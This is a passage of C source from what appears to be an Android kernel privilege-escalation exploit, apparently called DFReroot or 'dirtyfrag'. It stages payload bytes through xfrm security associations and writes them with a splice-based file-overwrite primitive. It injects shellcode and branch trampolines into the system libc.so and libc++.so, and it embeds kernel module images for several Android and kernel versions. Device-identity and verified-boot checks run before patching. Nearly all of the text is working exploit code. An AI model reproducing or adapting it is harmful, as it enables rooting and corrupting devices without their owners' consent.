        file_fd = open(path, O_RDONLY);
        if (file_fd < 0) {
            PLOGE("open");
            return -1;
        }
    }
    /* Install 40 xfrm SAs, one per 4-byte chunk.  Each carries the
     * desired payload word in its seq_hi field. */
    for (int i = 0; i < len / 4; i++) {
        uint32_t spi = beginspi + i;
        uint32_t seqhi =
            ((uint32_t) addr[i * 4 + 0] << 24) |
            ((uint32_t) addr[i * 4 + 1] << 16) |
            ((uint32_t) addr[i * 4 + 2] << 8) |
            ((uint32_t) addr[i * 4 + 3]);
        int ret = add_xfrm_sa(spi, seqhi);
        if (ret < 0) {
            LOGE("add_xfrm_sa #%d failed: %d", i, ret);
            close(file_fd);
            return -1;
        }
        //LOGI("%d: %02x %02x %02x %02x", i, addr[i*4], addr[i*4+1], addr[i*4+2], addr[i*4+3]);
    }
    LOGI("installed %zu xfrm SAs", len / 4);
    LOGD("patch at offset %zu", foff);
    //REPORTLN("patch at offset %zu", foff);

    struct WriteCost cost = {0, 0, 0, 0, 0};
    cost.open_ns = helper_open_ns;
    /*
     * Opened once, here, and still counted as setup so the WRITECOST report
     * stays comparable with the boots that paid it per write: `s_us` is the
     * same quantity measured in the same place, and it should now read in the
     * low hundreds of microseconds rather than 1 221 ms.
     */
    struct WriteChannel ch;
    const unsigned long long t_chan = dfr_now_ns();
    if (channel_open(&ch) < 0) {
        LOGE("channel_open failed");
        if (file_fd >= 0) close(file_fd);
        return -1;
    }
    dfr_add_span(&cost.setup_ns, t_chan, dfr_now_ns());
    /*
     * AFTER channel_open, because the helper is handed ch->pfd[1]; and only
     * when the exec would otherwise run, so a patch that opened the file
     * directly is untouched.
     *
     * `HL on=` is its own line rather than a reinterpretation of `WC h=`: h
     * says the exec path was NEEDED and on says whether the loop served it, and
     * a reader of a future boot must be able to tell "the loop ran" from "the
     * loop never started and 1 648 execs did the work" (AGENTS.md 3.7).
     */
    struct HelperLoop hl = {-1, -1, -1};
    const struct HelperLoop *hlp = NULL;
    if (loop_helper) {
        const unsigned long long t_loop = dfr_now_ns();
        if (helper_loop_start(&ch, &hl) == 0) {
            hlp = &hl;
            REPORTLN("HL on=1");
        } else {
            REPORTLN("HL on=0");
        }
        dfr_add_span(&cost.setup_ns, t_loop, dfr_now_ns());
    }
    for (int i = 0; i < len / 4; i++) {
        uint32_t spi = beginspi + i;
        off_t off = foff + i * 4;
        if (do_one_write(&ch, hlp, file_fd, off, spi, loop_helper, &cost) < 0) {
            LOGW("do_one_write #%d at off=0x%lx failed", i, (long) off);
            /* The channel goes with the failure: its pipe may hold a partial
             * drain, and nothing may write on it again (struct WriteChannel). */
            helper_loop_close(&hl);
            channel_close(&ch);
            if (file_fd >= 0) close(file_fd);
            return -1;
        }
        //LOGD("do_one_write #%d at off=0x%lx", i, (long) off);
        if (i % 100 == 0) {
            LOGD("wrote %d", i * 4);
            REPORT("%d ...", i*4);
        }
    }
    LOGI("wrote %d bytes to %s starting at 0x%x", len, path, foff);
    //REPORTLN("\nwrote %d bytes to %s starting at 0x%x", len, path, foff);
    REPORTLN("patched %zu bytes", len);
    /*
     * ONE NUMBER PER LINE, and each line short enough to survive.
     *
     * The first version of this emitted a single rich line and lost every
     * number to `DfrRootCoordinator.profileLabel`, which truncates each mark at
     * 28 characters - so boot f8c1bb89 came back with
     * `[DFR][WRITECOST]_n=208_helpe` and nothing else. The comment on that
     * function says what the channel is for in its first sentence ("the
     * profile's value is WHEN, not what"), sixty lines below the mark budget
     * this project had just widened, and the payload went through it anyway.
     *
     * So the tag is short and every value gets its own REPORTLN, with names cut
     * until the WIDEST value the format can render still fits - not until the
     * values we expect fit. A %llu is twenty digits wide in the worst case, and
     * sizing a diagnostic to the numbers it is predicted to print is how the
     * prediction gets to decide whether the measurement survives.
     *
     *   WC n=N h=H   N writes measured, H is use_helper as 0 or 1
     *   WC t_us=     total, the whole call including teardown
     *   WC s_us=     setup: two sockets, bind, setsockopt x2, connect, pipe,
     *                and their teardown - the hoisting candidate
     *   WC h_us=     clone + execl(crash_dump64) + waitpid, use_helper only
     *   WC r_us=     the rest: vmsplice/splice, the primitive itself
     *   WC m_ns=     mean nanoseconds per write
     *
     * Microseconds because the marks are milliseconds and the per-write mean is
     * a fraction of one; nanoseconds for the mean for the same reason.
     */
    if (cost.n > 0) {
        unsigned long long accounted = cost.setup_ns + cost.helper_ns + cost.open_ns;
        unsigned long long rest = cost.total_ns > accounted
                ? cost.total_ns - accounted : 0;
        REPORTLN("WC n=%u h=%u", cost.n, (unsigned) !!loop_helper);
        REPORTLN("WC t_us=%llu", cost.total_ns / 1000);
        REPORTLN("WC s_us=%llu", cost.setup_ns / 1000);
        REPORTLN("WC h_us=%llu", cost.helper_ns / 1000);
    REPORTLN("WC o_us=%llu", cost.open_ns / 1000);
        REPORTLN("WC r_us=%llu", rest / 1000);
        REPORTLN("WC m_ns=%llu", cost.total_ns / cost.n);
    }
    /* The helper goes before the channel: closing ctrl_w is what ends it, and
     * it must be reaped while its pipes still exist. */
    helper_loop_close(&hl);
    channel_close(&ch);
    // not close, hold it
    // LOGD("leaked fd %d", file_fd);
    if (file_fd >= 0) close(file_fd);
    return 0;
}

extern char stage1_start[];
extern char stage1_data[];
extern uint32_t stage1_len;
extern char stage1_first_inst_copy[];

extern char stage2_start[];
extern char stage2_data[];
extern uint32_t stage2_len;
extern char stage2_first_inst_copy[];

int find_hook_target(const char *libcxx, const char* symname, uint64_t *hook_target, uint64_t *payload_target, uint32_t* first_instruction);

int patch_libc(struct Reporter *reporter) {
    /* Which stage these gate numbers belong to. */
    static const char *const GATE_TAG = "GL";

    /* Independent JNI entry point (StageReceiver transaction 2): re-run BOTH
     * fail-closed gates so patchLibc() cannot corrupt libc on a mismatched
     * device, nor on the ZZIC target while Gate G is unproven, without
     * patch_ko() having run first. */
    dfr_target_class cls = DFR_TARGET_UPSTREAM_GENERIC;
    const unsigned long long t_gt = dfr_now_ns();
    int gt_rc = gate_target(reporter, &cls, DFR_ART_LIBC);
    unsigned long long gt_ns = 0;
    dfr_add_span(&gt_ns, t_gt, dfr_now_ns());
    if (gt_rc != 0) {
        REPORTLN("[DFR][TARGET] aborting patch_libc: target gate refused");
        return 1;
    }
    const unsigned long long t_gm = dfr_now_ns();
    int gm_rc = gate_module_policy(reporter, cls);
    unsigned long long gm_ns = 0;
    dfr_add_span(&gm_ns, t_gm, dfr_now_ns());
    report_gate_cost(reporter, GATE_TAG, gt_ns, gm_ns);
    if (gm_rc != 0) {
        REPORTLN("[DFR][TARGET] aborting patch_libc: module policy refused");
        return 1;
    }
    uint64_t hook_offset, shellcode_offset;
    uint32_t first_insn;
    int ret;
    ret = find_hook_target("/system/lib64/libc.so",  "__libc_init", &hook_offset, &shellcode_offset, &first_insn);
    if (ret) {
        LOGE("find_hook_target");
        REPORTLN("find libc hook target failed");
        return ret;
    }

    LOGD("hook libc offset: %llx shellcode off %llx payload len %d", hook_offset, shellcode_offset, stage2_len);
    // REPORTLN("hook libc offset: %llx shellcode off %llx payload len %d", hook_offset, shellcode_offset, stage2_len);

    // Aarch64 branch
    const uint32_t BRANCH = 0x14000000;

    // Build branch instruction for first instruction of hook target.
    uint32_t hook_data = BRANCH;
    uint32_t start_offset = (char*)stage2_start - (char*)stage2_data;
    size_t offs = shellcode_offset + start_offset - hook_offset;
    LOGI("jump off %lx", offs);
    // REPORTLN("jump off %lx", offs);
    hook_data |= ((offs) >> 2) & ((1 << 26) - 1);
    int hook_data_size = 4;
    LOGI("hook insn: %x", hook_data);
    // REPORTLN("hook insn: %x", hook_data);

    // Check if already hooked
    if (first_insn == hook_data) {
        LOGI("hook already installed, skipping re-patch");
        REPORTLN("hook already installed, skipping re-patch");
        return 0;
    }

    // Jump back to hook target + 4.
    uint32_t jmpback = BRANCH;
    jmpback |= (((hook_offset + 4) - (shellcode_offset + stage2_len - 4)) >> 2) & 0x3ffffff;
    *(uint32_t *)&stage2_data[stage2_len - 4] = jmpback;

    *(uint32_t *)&stage2_first_inst_copy[0] = first_insn;

    REPORTLN("Shell code size: %d 0x%x bytes", stage2_len, stage2_len);

    size_t foff = shellcode_offset;

    REPORTLN("* patch #3");
    ret = patch_file("/system/lib64/libc.so", stage2_data, stage2_len, foff, 0xDEADBE10, 0, reporter);
    if (ret) {
        LOGE("patch shellcode err %d", ret);
        REPORTLN("patch shellcode err: %d", ret);
        return ret;
    }

    REPORTLN("* patch #4");
    ret = patch_file("/system/lib64/libc.so", (char*) &hook_data, sizeof(hook_data), hook_offset, 0xDEADBCCC, 0, reporter);
    if (ret) {
        REPORTLN("patching trampoline err %d", ret);
        LOGE("patch trampoline err %d", ret);
        return ret;
    }
    return 0;
}

int patch_cxx(int run_index, struct Reporter *reporter) {
    /* Which stage these gate numbers belong to. */
    static const char *const GATE_TAG = "GX";

    /* Independent JNI entry point (StageReceiver transaction 3): re-run BOTH
     * fail-closed gates so patchCxx() cannot corrupt libc++ on a mismatched
     * device, nor on the ZZIC target while Gate G is unproven, without
     * patch_ko() first. */
    dfr_target_class cls = DFR_TARGET_UPSTREAM_GENERIC;
    const unsigned long long t_gt = dfr_now_ns();
    int gt_rc = gate_target(reporter, &cls, DFR_ART_LIBCXX);
    unsigned long long gt_ns = 0;
    dfr_add_span(&gt_ns, t_gt, dfr_now_ns());
    if (gt_rc != 0) {
        REPORTLN("[DFR][TARGET] aborting patch_cxx: target gate refused");
        return 1;
    }
    const unsigned long long t_gm = dfr_now_ns();
    int gm_rc = gate_module_policy(reporter, cls);
    unsigned long long gm_ns = 0;
    dfr_add_span(&gm_ns, t_gm, dfr_now_ns());
    report_gate_cost(reporter, GATE_TAG, gt_ns, gm_ns);
    if (gm_rc != 0) {
        REPORTLN("[DFR][TARGET] aborting patch_cxx: module policy refused");
        return 1;
    }
    uint64_t hook_offset, shellcode_offset;
    uint32_t first_insn;
    int ret;
    ret = find_hook_target("/system/lib64/libc++.so",  "_ZNSt3__113basic_ostreamIcNS_11char_traitsIcEEE6sentryC1ERS3_", &hook_offset, &shellcode_offset, &first_insn);
    if (ret) {
        LOGE("find cxx hook target err: %d", ret);
        REPORTLN("find cxx hook target err: %d", ret);
        return ret;
    }

    LOGD("hook offset: %llx shellcode off %llx payload len %d", hook_offset, shellcode_offset, stage1_len);
    // REPORTLN("hook offset: %llx shellcode off %llx payload len %d", hook_offset, shellcode_offset, stage1_len);

    // Aarch64 branch
    const uint32_t BRANCH = 0x14000000;

    // Build branch instruction for first instruction of hook target.
    uint32_t hook_data = BRANCH;
    uint32_t start_offset = (char*)stage1_start - (char*)stage1_data;
    size_t offs = shellcode_offset + start_offset - hook_offset;
    LOGI("jump off %lx", offs);
    //REPORTLN("jump off %lx", offs);
    hook_data |= ((offs) >> 2) & ((1 << 26) - 1);
    int hook_data_size = 4;
    LOGI("hook insn: %x", hook_data);
    //REPORTLN("hook insn: %x", hook_data);

    // Check if already hooked
    if (first_insn == hook_data) {
        LOGI("hook already installed, skipping re-patch");
        REPORTLN("hook already installed, skipping re-patch");
        return 0;
    }

    //sprintf(stage1_filename, "/dev/.dirtypipe-%04d", run_index);
    //LOGI("Stage1 debug filename: %s", stage1_filename);
    // strcpy(stage1_stage2_libname, "");

    // Jump back to hook target + 4.
    uint32_t jmpback = BRANCH;
    jmpback |= (((hook_offset + 4) - (shellcode_offset + stage1_len - 4)) >> 2) & 0x3ffffff;
    *(uint32_t *)&stage1_data[stage1_len - 4] = jmpback;

    *(uint32_t *)&stage1_first_inst_copy[0] = first_insn;

    //REPORTLN("Shell code size: %d 0x%x bytes\n", stage1_len, stage1_len);

    size_t foff = shellcode_offset;

    LOGI("patching libc++ shellcode");
    REPORTLN("patch #5");
    ret = patch_file("/system/lib64/libc++.so", stage1_data, stage1_len, foff, 0xDEADBE10, 0, reporter);
    if (ret) {
        REPORTLN("patch libc++ shellcode err %d", ret);
        LOGE("patch libc++ shellcode err %d", ret);
        return ret;
    }

    REPORTLN("patch #6");
    LOGI("patching libc++ trampoline");
    ret = patch_file("/system/lib64/libc++.so", (char*) &hook_data, sizeof(hook_data), hook_offset, 0xDEADBCCC, 0, reporter);
    if (ret) {
        REPORTLN("patch libc++ trampoline err %d", ret);
        LOGE("patch libc++ trampoline err %d", ret);
        return ret;
    }
    return 0;
}

asm(
    ".section .rodata\n"
    ".global dirtyfrag_ko_12_5_10_start\n"
    ".global dirtyfrag_ko_12_5_10_end\n"
    "dirtyfrag_ko_12_5_10_start:\n"
    ".incbin \"dirtyfrag-android12-5.10.ko\"\n"
    "dirtyfrag_ko_12_5_10_end:\n"
    ".global dirtyfrag_ko_13_5_10_start\n"
    ".global dirtyfrag_ko_13_5_10_end\n"
    "dirtyfrag_ko_13_5_10_start:\n"
    ".incbin \"dirtyfrag-android13-5.10.ko\"\n"
    "dirtyfrag_ko_13_5_10_end:\n"
    ".global dirtyfrag_ko_13_5_15_start\n"
    ".global dirtyfrag_ko_13_5_15_end\n"
    "dirtyfrag_ko_13_5_15_start:\n"
    ".incbin \"dirtyfrag-android13-5.15.ko\"\n"
    "dirtyfrag_ko_13_5_15_end:\n"
    ".global dirtyfrag_ko_14_5_15_start\n"
    ".global dirtyfrag_ko_14_5_15_end\n"
    "dirtyfrag_ko_14_5_15_start:\n"
    ".incbin \"dirtyfrag-android14-5.15.ko\"\n"
    "dirtyfrag_ko_14_5_15_end:\n"
    ".global dirtyfrag_ko_14_6_1_start\n"
    ".global dirtyfrag_ko_14_6_1_end\n"
    "dirtyfrag_ko_14_6_1_start:\n"
    ".incbin \"dirtyfrag-android14-6.1.ko\"\n"
    "dirtyfrag_ko_14_6_1_end:\n"
    ".global dirtyfrag_ko_15_6_6_start\n"
    ".global dirtyfrag_ko_15_6_6_end\n"
    "dirtyfrag_ko_15_6_6_start:\n"
    ".incbin \"dirtyfrag-android15-6.6.ko\"\n"
    "dirtyfrag_ko_15_6_6_end:\n"
    ".global dirtyfrag_ko_16_6_12_start\n"
    ".global dirtyfrag_ko_16_6_12_end\n"
    "dirtyfrag_ko_16_6_12_start:\n"
    ".incbin \"dirtyfrag-android16-6.12.ko\"\n"
    "dirtyfrag_ko_16_6_12_end:\n"
    ".global dirtyfrag_ko_17_6_18_start\n"
    ".global dirtyfrag_ko_17_6_18_end\n"
    "dirtyfrag_ko_17_6_18_start:\n"
    ".incbin \"dirtyfrag-android17-6.18.ko\"\n"
    "dirtyfrag_ko_17_6_18_end:\n"
);

/*
 * The ZZIC module, deliberately NOT part of the family table above.
 *
 * dfr_select_ko_image() selects by (android_release, kernel major, minor), and
 * on this firmware that is (15, 6, 6) - the same key as the generic upstream
 * android15-6.6 module, which every other android15/6.6 device gets and which
 * must keep getting it unchanged. So this image is reachable only from the
 * explicit DFR_TARGET_S25U_ZZIC branch in patch_ko(), never from family
 * selection. Kernel-family selection is not identity (AGENTS.md section 7), and
 * this is the one place the difference is load-bearing: the two modules differ
 * only in their __versions CRCs, and offering the ZZIC one to a device that is
 * merely android15-6.6 would hand it a table built for another kernel.
 */
asm(
    ".section .rodata\n"
    ".global dirtyfrag_ko_zzic_start\n"
    ".global dirtyfrag_ko_zzic_end\n"
    "dirtyfrag_ko_zzic_start:\n"
    ".incbin \"dirtyfrag-android15-6.6-S938BXXUCZZIC.ko\"\n"
    "dirtyfrag_ko_zzic_end:\n"
);

#if DFR_DZIF_KO_VERIFIED
asm(
    ".section .rodata\n"
    ".global dirtyfrag_ko_dzif_start\n"
    ".global dirtyfrag_ko_dzif_end\n"
    "dirtyfrag_ko_dzif_start:\n"
    ".incbin \"dirtyfrag-android15-6.6-S938BXXUCDZIF.ko\"\n"
    "dirtyfrag_ko_dzif_end:\n"
);
#endif

asm(
    ".section .rodata\n"
    ".global splice_helper_start\n"
    ".global splice_helper_end\n"
    "splice_helper_start:\n"
    ".incbin \"splicehelper\"\n"
    /* patch_file writes len/4 words, so a payload whose size is not a multiple
     * of four would have its last bytes silently dropped - a truncated helper
     * written into crash_dump64 and executed there. 832 bytes happened to be
     * aligned; nothing guaranteed it, and this change grows the file. */
    ".balign 4\n"
    "splice_helper_end:\n"
    );

extern char dirtyfrag_ko_12_5_10_start[];
extern char dirtyfrag_ko_12_5_10_end[];
extern char dirtyfrag_ko_13_5_10_start[];
extern char dirtyfrag_ko_13_5_10_end[];
extern char dirtyfrag_ko_13_5_15_start[];
extern char dirtyfrag_ko_13_5_15_end[];
extern char dirtyfrag_ko_14_5_15_start[];
extern char dirtyfrag_ko_14_5_15_end[];
extern char dirtyfrag_ko_14_6_1_start[];
extern char dirtyfrag_ko_14_6_1_end[];
extern char dirtyfrag_ko_15_6_6_start[];
extern char dirtyfrag_ko_15_6_6_end[];
extern char dirtyfrag_ko_16_6_12_start[];
extern char dirtyfrag_ko_16_6_12_end[];
extern char dirtyfrag_ko_17_6_18_start[];
extern char dirtyfrag_ko_17_6_18_end[];
extern char dirtyfrag_ko_zzic_start[];
extern char dirtyfrag_ko_zzic_end[];
#if DFR_DZIF_KO_VERIFIED
extern char dirtyfrag_ko_dzif_start[];
extern char dirtyfrag_ko_dzif_end[];
#endif
extern char splice_helper_start[];
extern char splice_helper_end[];

/*
 * The compiled-in module table. Kernel-FAMILY selection (dfr_select_ko_image)
 * and the uname parse (dfr_parse_kernel_versions) live in target_profile.c so
 * that the identical logic is exercised by the off-device unit tests; this
 * table is the only part that must stay here because it points at the .incbin
 * payload symbols above. Behaviour is unchanged from upstream.
 */
static const struct KoImage ko_images[] = {
    {12, 5, 10, dirtyfrag_ko_12_5_10_start, dirtyfrag_ko_12_5_10_end},
    {13, 5, 10, dirtyfrag_ko_13_5_10_start, dirtyfrag_ko_13_5_10_end},
    {13, 5, 15, dirtyfrag_ko_13_5_15_start, dirtyfrag_ko_13_5_15_end},
    {14, 5, 15, dirtyfrag_ko_14_5_15_start, dirtyfrag_ko_14_5_15_end},
    {14, 6, 1, dirtyfrag_ko_14_6_1_start, dirtyfrag_ko_14_6_1_end},
    {15, 6, 6, dirtyfrag_ko_15_6_6_start, dirtyfrag_ko_15_6_6_end},
    {16, 6, 12, dirtyfrag_ko_16_6_12_start, dirtyfrag_ko_16_6_12_end},
    {17, 6, 18, dirtyfrag_ko_17_6_18_start, dirtyfrag_ko_17_6_18_end},
};
#define KO_IMAGES_N (sizeof(ko_images) / sizeof(ko_images[0]))

/*
 * The exact-ZZIC module, selected by identity rather than by kernel family.
 * The version triple is filled in for the log line only; nothing looks it up,
 * because putting this image anywhere dfr_select_ko_image() can reach would
 * make a generic android15-6.6 device eligible for it.
 */
static const struct KoImage ko_image_zzic = {
    15, 6, 6, dirtyfrag_ko_zzic_start, dirtyfrag_ko_zzic_end
};

#if DFR_DZIF_KO_VERIFIED
static const struct KoImage ko_image_dzif = {
    15, 6, 6, dirtyfrag_ko_dzif_start, dirtyfrag_ko_dzif_end
};
#endif

static const struct KoImage *select_ko_image(int android_release, int kver_major, int kver_minor) {
    return dfr_select_ko_image(ko_images, KO_IMAGES_N, android_release, kver_major, kver_minor);
}

static int read_device_versions(int *android_release, int *kver_major, int *kver_minor) {
    struct utsname u;
    if (uname(&u) != 0)
        return -1;
    return dfr_parse_kernel_versions(u.release, android_release, kver_major, kver_minor);
}

/* -------- Gate A/B: fail-closed target identity + userspace validation -------- */

static void prop_get(const char *key, char *out, size_t outlen, const char *dflt) {
    char buf[PROP_VALUE_MAX];
    int n = __system_property_get(key, buf);
    if (n <= 0) {
        snprintf(out, outlen, "%s", dflt ? dflt : "");
    } else {
        snprintf(out, outlen, "%s", buf);
    }
}

/* Compare one userspace artefact's SHA-256 against the profile; log the gate. */
/*
 * What one stage's gates spent, decomposed. DIAGNOSTIC ONLY.
 *
 * The residual between native_ms and (patching + trigger) measured 213 ms on
 * boot d0c8fe93, 356 ms on 46d970cc and 367 ms on af3419ab - the largest item
 * the chain still controls now that the helper is 99-154 ms and the trigger is
 * 60 ms, and the only one never decomposed. 356 ms for identity comparisons is
 * a lot, so the question is which of the four parts of a gate it is: the
 * property reads, the SHA-256 of a whole artefact, the AVB provenance, or the
 * module policy.
 *
 * A file-scope static rather than a pointer threaded through gate_hash() and
 * gate_vendor_provenance(): those two are only ever called from inside
 * gate_target(), which resets this at entry, and the stages run strictly one
 * after another. A parameter would change three signatures to carry a number
 * that no gate reads.
 *
 * NOTHING here feeds a decision. A gate that consulted its own cost would be a
 * gate whose verdict depends on how fast the device is (AGENTS.md 2).
 */
struct GateCost {
    unsigned long long prop_ns;
    unsigned long long hash_ns;
    unsigned long long prov_ns;
    unsigned long long hashed_bytes;
};
static struct GateCost g_gate;

static int gate_hash_inner(struct Reporter *reporter, const char *tag,
                     const char *path, const char *expected, int required) {
    if (expected == NULL || expected[0] == 0) {
        if (required) {
            /*
             * An artefact this stage is about to WRITE must have an established
             * pristine identity. "We never captured the hash" is not evidence of
             * a match, so on the exact target it is a refusal, not an UNKNOWN.
             */
            REPORTLN("[DFR][USERSPACE] %s FAIL required hash is not pinned path=%s", tag, path);
            return -1;
        }
        REPORTLN("[DFR][USERSPACE] %s UNKNOWN (no pinned hash) path=%s", tag, path);
        return 0;
    }
    char hex[65];
    if (dfr_sha256_file_hex(path, hex) != 0) {
        REPORTLN("[DFR][USERSPACE] %s FAIL cannot read %s (errno=%d)", tag, path, errno);
        return -1;
    }
    if (strcmp(hex, expected) != 0) {
        REPORTLN("[DFR][USERSPACE] %s FAIL %s", tag, path);
        REPORTLN("[DFR][USERSPACE]   expected=%s", expected);
        REPORTLN("[DFR][USERSPACE]   actual  =%s", hex);
        return -1;
    }
    REPORTLN("[DFR][USERSPACE] %s PASS %s", tag, path);
    return 0;
}

/*
 * Times the whole call, including every refusal path.
 *
 * A wrapper rather than a span per return, for the reason do_one_write() gives:
 * there are five exits here and an edit that adds a sixth would silently stop
 * counting, which is the measurement-shaped version of a gate enforced in one
 * entry point (AGENTS.md 3.2).
 *
 * The refusal paths are timed too, on purpose. A gate that refuses still spent
 * the time, and a stage that refuses after 300 ms is a different reading from
 * one that refuses immediately.
 */
static int gate_hash(struct Reporter *reporter, const char *tag,
                     const char *path, const char *expected, int required) {
    const unsigned long long t0 = dfr_now_ns();
    int rc = gate_hash_inner(reporter, tag, path, expected, required);
    dfr_add_span(&g_gate.hash_ns, t0, dfr_now_ns());
    return rc;
}

/*
 * The provenance gate compares against DFR_EACCES (target_profile.h keeps
 * itself free of <errno.h> so the host tests compile it unchanged). Prove the
 * two agree here, where the real errno.h is in scope.
 */
_Static_assert(EACCES == DFR_EACCES, "DFR_EACCES must equal the platform EACCES");

/*
 * Collect everything dfr_vendor_provenance_eval() needs. Every field is read
 * best-effort: a value that cannot be read stays NULL/-1, and the pure
 * evaluator - not this collector - decides what that means.
 */
struct VendorObsBuf {
    char vbs[PROP_VALUE_MAX], vds[PROP_VALUE_MAX], fl[PROP_VALUE_MAX];
    char vm[PROP_VALUE_MAX], dig[PROP_VALUE_MAX], avb[PROP_VALUE_MAX];
    char alg[PROP_VALUE_MAX];
    char fstype[64];
    char direct_hex[65];
    char context[256];
};

static void collect_vendor_observation(const char *path,
                                       struct VendorObsBuf *buf,
                                       struct VendorObservation *o) {
    memset(o, 0, sizeof(*o));
    o->vendor_ro = -1;
    o->size = -1;

    prop_get("ro.boot.verifiedbootstate",   buf->vbs, sizeof(buf->vbs), "");
    prop_get("ro.boot.vbmeta.device_state", buf->vds, sizeof(buf->vds), "");
    prop_get("ro.boot.flash.locked",        buf->fl,  sizeof(buf->fl),  "");
    prop_get("ro.boot.veritymode",          buf->vm,  sizeof(buf->vm),  "");
    prop_get("ro.boot.vbmeta.digest",       buf->dig, sizeof(buf->dig), "");
    prop_get("ro.boot.vbmeta.avb_version",  buf->avb, sizeof(buf->avb), "");
    prop_get("ro.boot.vbmeta.hash_alg",     buf->alg, sizeof(buf->alg), "");
    /* An unset property is "unreadable", not "empty and therefore equal". */
    o->verified_boot_state = buf->vbs[0] ? buf->vbs : NULL;
    o->vbmeta_device_state = buf->vds[0] ? buf->vds : NULL;
    o->flash_locked        = buf->fl[0]  ? buf->fl  : NULL;
    o->verity_mode         = buf->vm[0]  ? buf->vm  : NULL;
    o->vbmeta_digest       = buf->dig[0] ? buf->dig : NULL;
    o->vbmeta_avb_version  = buf->avb[0] ? buf->avb : NULL;
    o->vbmeta_hash_alg     = buf->alg[0] ? buf->alg : NULL;

    buf->fstype[0] = 0;
    {
        /* /proc/self/mountinfo is readable from every domain we run in. */
        int fd = open("/proc/self/mountinfo", O_RDONLY);
        if (fd >= 0) {
            static char mi[65536];
            size_t off = 0;
            ssize_t n;
            while (off + 1 < sizeof(mi) &&
                   (n = read(fd, mi + off, sizeof(mi) - 1 - off)) > 0)
                off += (size_t)n;
            mi[off] = 0;
            close(fd);
            if (dfr_mountinfo_lookup(mi, "/vendor", buf->fstype,
                                     sizeof(buf->fstype), &o->vendor_ro))
                o->vendor_fstype = buf->fstype[0] ? buf->fstype : NULL;
        }
    }

    /* Observational getattr: may itself be denied when open(2) is denied. */
    {
        struct stat st;
        if (stat(path, &st) == 0)
            o->size = (long) st.st_size;
    }
    buf->context[0] = 0;
    {
        ssize_t n = getxattr(path, "security.selinux", buf->context,
                             sizeof(buf->context) - 1);
        if (n > 0) {
            buf->context[n] = 0;
            /* the label is stored NUL-terminated; trim a trailing NUL */
            if (n > 0 && buf->context[n - 1] == 0) buf->context[n - 1] = 0;
            o->context = buf->context;
        }
    }

    /* The direct read the v2.0.2 gate demanded. Keep trying it: when the
     * domain IS allowed, a direct digest is the strongest proof available. */
    errno = 0;
    if (dfr_sha256_file_hex(path, buf->direct_hex) == 0) {
        o->direct_sha256 = buf->direct_hex;
        o->direct_errno = 0;
    } else {
        o->direct_sha256 = NULL;
        o->direct_errno = errno;
    }
}

/*
 * Gate B, vendor ELF. Replaces the v2.0.2 direct-hash-only check, which was
 * unsatisfiable by construction: the domain DFReroot runs in cannot open the
 * file (EACCES), which is exactly why patch_ko() writes it through the
 * crash_dump64 helper instead of opening it. See target_profile.h.
 */
static int gate_vendor_provenance_inner(struct Reporter *reporter,
                                  dfr_target_class cls,
                                  const struct TargetProfile *p) {
    struct VendorObsBuf buf;
    struct VendorObservation o;
    struct VendorProvMatch m;
    collect_vendor_observation(target_lib_path, &buf, &o);
    dfr_vendor_prov v = dfr_vendor_provenance_eval(cls, p, &o, &m);
    if (v == DFR_VENDOR_PROV_NOT_APPLICABLE)
        return 0;

    if (m.direct_available) {
        REPORTLN("[DFR][USERSPACE] ZZIC_VENDOR_DIRECT_HASH=%s (%s)",
                 m.direct_ok ? "PASS" : "MISMATCH", o.direct_sha256);
    } else if (o.direct_errno == DFR_EACCES) {
        REPORTLN("[DFR][USERSPACE] ZZIC_VENDOR_DIRECT_HASH=UNAVAILABLE_EACCES"
                 " (%s not openable from this SELinux domain; expected on ZZIC)",
                 target_lib_path);
    } else {
        REPORTLN("[DFR][USERSPACE] ZZIC_VENDOR_DIRECT_HASH=UNAVAILABLE errno=%d",
                 o.direct_errno);
    }

    REPORTLN("[DFR][USERSPACE] VENDOR_PROV verifiedbootstate=%s (%s)",
             o.verified_boot_state ? o.verified_boot_state : "<unset>",
             m.verified_boot_state_ok ? "ok" : "MISMATCH");
    REPORTLN("[DFR][USERSPACE] VENDOR_PROV vbmeta.device_state=%s (%s)",
             o.vbmeta_device_state ? o.vbmeta_device_state : "<unset>",
             m.vbmeta_device_state_ok ? "ok" : "MISMATCH");
    REPORTLN("[DFR][USERSPACE] VENDOR_PROV flash.locked=%s (%s)",
             o.flash_locked ? o.flash_locked : "<unset>",
             m.flash_locked_ok ? "ok" : "MISMATCH");
    REPORTLN("[DFR][USERSPACE] VENDOR_PROV veritymode=%s (%s)",
             o.verity_mode ? o.verity_mode : "<unset>",
             m.verity_mode_ok ? "ok" : "MISMATCH");
    REPORTLN("[DFR][USERSPACE] VENDOR_PROV vbmeta.digest=%s (%s)",
             o.vbmeta_digest ? o.vbmeta_digest : "<unset>",
             m.vbmeta_digest_ok ? "ok" : "MISMATCH");
    REPORTLN("[DFR][USERSPACE] VENDOR_PROV vbmeta.avb_version=%s hash_alg=%s (%s/%s)",
             o.vbmeta_avb_version ? o.vbmeta_avb_version : "<unset>",
             o.vbmeta_hash_alg ? o.vbmeta_hash_alg : "<unset>",
             m.vbmeta_avb_version_ok ? "ok" : "MISMATCH",
             m.vbmeta_hash_alg_ok ? "ok" : "MISMATCH");
    REPORTLN("[DFR][USERSPACE] VENDOR_PROV /vendor fstype=%s ro=%d (%s/%s)",
             o.vendor_fstype ? o.vendor_fstype : "<unknown>", o.vendor_ro,
             m.vendor_fstype_ok ? "ok" : "MISMATCH",
             m.vendor_ro_ok ? "ok" : "MISMATCH");
    if (m.size_checked)
        REPORTLN("[DFR][USERSPACE] VENDOR_PROV size=%ld (%s)", o.size,
                 m.size_ok ? "ok" : "MISMATCH");
    else
        REPORTLN("[DFR][USERSPACE] VENDOR_PROV size=SKIP (getattr unavailable)");
    if (m.context_checked)
        REPORTLN("[DFR][USERSPACE] VENDOR_PROV context=%s (%s)", o.context,
                 m.context_ok ? "ok" : "MISMATCH");
    else
        REPORTLN("[DFR][USERSPACE] VENDOR_PROV context=SKIP (getxattr unavailable)");

    REPORTLN("[DFR][USERSPACE] ZZIC_VENDOR_PROVENANCE=%s", dfr_vendor_prov_name(v));
    if (dfr_vendor_prov_permits(v))
        return 0;
    REPORTLN("[DFR][USERSPACE] ZZIC_VENDOR_ELF FAIL the pinned vendor artefact's"
             " provenance could not be established. Refusing before any patch.");
    return -1;
}

/* Same shape and same reason as gate_hash's wrapper above. */
static int gate_vendor_provenance(struct Reporter *reporter,
                                  dfr_target_class cls,
                                  const struct TargetProfile *p) {
    const unsigned long long t0 = dfr_now_ns();
    int rc = gate_vendor_provenance_inner(reporter, cls, p);
